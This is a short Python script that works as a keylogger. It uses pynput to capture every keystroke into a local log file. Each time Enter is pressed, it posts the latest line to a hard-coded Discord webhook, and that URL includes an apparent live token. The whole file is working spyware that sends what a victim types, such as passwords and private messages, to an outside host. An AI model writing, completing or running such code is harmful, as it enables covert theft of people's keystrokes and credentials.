from pynput.keyboard import Key, Listener
import requests

webhook_url = 'https://discord.com/api/webhooks/1463953473690402920/INJCRzu_JOUalYUmJR3FFZj6jGZvhd3_qDy1mRLk_xAsfpfvh7lqUb7bgA0fYMr9TV7M'

def send_data():
    with open('log.txt', 'r', encoding='utf-8') as f:
        last_line = f.readlines()[-1]

        data = {
            'content': last_line
        }

        requests.post(webhook_url, json=data)


count = 0
keys = []

def on_press(key: Key):
    global keys, count
    keys.append(key)
    count += 1

    if count >= 1:
        count = 0
        write(keys)
        keys = []

def write(keys):
    with open('log.txt', 'a+', encoding='utf-8') as f:
        for key in keys:
            k = str(key).replace('\'','')
            if k.find('enter') > 0:
                f.write('\n')
                send_data()
            elif k.find('backspace') > 0:
                f.seek(0, 2)
                size = f.tell()
                if size > 0:
                    f.truncate(size - 1)
            elif k.find('space') > 0:
                f.write(' ')
            elif k.find('shift') > 0:
                pass
            else:
                f.write(k)

with Listener(on_press=on_press) as listener:
    listener.join()
